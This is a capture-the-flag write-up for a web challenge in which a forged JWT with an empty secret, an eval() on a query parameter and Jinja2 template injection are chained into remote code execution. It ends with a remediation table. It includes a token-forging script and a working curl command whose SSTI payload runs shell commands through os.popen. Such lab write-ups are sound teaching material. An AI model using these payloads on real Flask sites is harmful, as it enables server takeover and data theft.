# Bossti — Writeup

**Category:** Web · **Difficulty:** Easy · **Flag:** `CDHC{"S$T1_V3RY_EZ_2_Pwn3D_C0ngr4t$"}`

A three-stage chain: **forge a JWT → inject into `eval()` → SSTI to RCE**, ending in `cat Flag.txt`.

---

## 1. Recon

The index page (`/`) serves a login form that POSTs a single field, `jwt`, to `/validate`.
On-page hints:

> boss is the #1 user! · admin is the #2 user!

The source (`ctf.py`) exposes these routes:

- `POST /validate` — parses the JWT; if `user_id`/`role` match, redirects to `/boss` or `/admin`.
- `GET /boss`, `GET /admin` — take a `data` query parameter and run `eval()` on it.

Three issues stand out.

### Bug 1 — empty JWT secret

```python
secret = ''
...
jwt.decode(token, secret, algorithms='HS256')
```

Tokens are verified with an empty key, so we can forge any payload — including `user_id=1, role=boss`.
(`generate_jwt()` exists but is never wired to a route, so the server hands out nothing; forging is the only way in.)

### Bug 2 — `eval()` on the query string

```python
@app.route('/boss')
def boss():
    jwt_token = request.args.get('data')
    data = eval(jwt_token)      # <-- attacker-controlled
    ans = data['hack']
```

`/validate` builds the redirect as `/boss?data=<python-dict-repr>` and `/boss` simply `eval()`s it
back. Because it's a plain GET parameter, **we can call `/boss` directly with any dict we want** — no
valid JWT required.

### Bug 3 — SSTI in the boss view

```python
if user_id == 1 and role == 'boss':
    return render_template_string(sstihtml % ans, jwt_token=jwt_token)
```

`ans` is `data['hack']`, fully attacker-controlled, concatenated into a template string that Jinja2
then renders — textbook **Server-Side Template Injection**. The preset `boss` user even hints at it
with `'hack': '{{ config }}'`.

---

## 2. Exploitation

### Intended path (forged token)

Mint a token with the empty secret:

```python
import jwt
token = jwt.encode(
    {'user_id': 1, 'role': 'boss', 'hack': "{{ config }}"},
    '', algorithm='HS256'
)
print(token)
```

Submit it on the login form → redirected to `/boss` → `{{ config }}` renders and leaks the Flask
config. Swapping `hack` for a richer Jinja payload upgrades the info-leak to RCE.

### Fast path (skip the JWT entirely)

Since `/boss` `eval()`s the `data` parameter directly, jump straight to SSTI → RCE:

```bash
curl -G "http://127.0.0.1:5000/boss" \
  --data-urlencode "data={'user_id':1,'role':'boss','hack':\"{{ lipsum.__globals__.os.popen('cat Flag.txt').read() }}\"}"
```

- `eval()` turns the string into a dict with `user_id=1, role=boss` → passes the check.
- `hack` carries the SSTI payload.
- `render_template_string()` executes it: `lipsum.__globals__.os` reaches the `os` module and
  `popen('cat Flag.txt').read()` returns the flag, rendered straight into the response.

### Flag

```
CDHC{"S$T1_V3RY_EZ_2_Pwn3D_C0ngr4t$"}
```

---

## 3. Root cause & remediation

| Bug | Root cause | Fix |
|-----|-----------|-----|
| Forgeable JWT | Empty / hard-coded signing secret | Strong random secret; reject empty keys on verify |
| `eval()` RCE | `eval()` on request data | Never `eval()` untrusted input; pass parsed JWT claims as data, don't re-`eval` a repr |
| SSTI | User input concatenated into template source | Render static templates with user data as **context**; never build template source from input |

Any one of these is fatal on its own; chained, they make the box a single-request RCE.
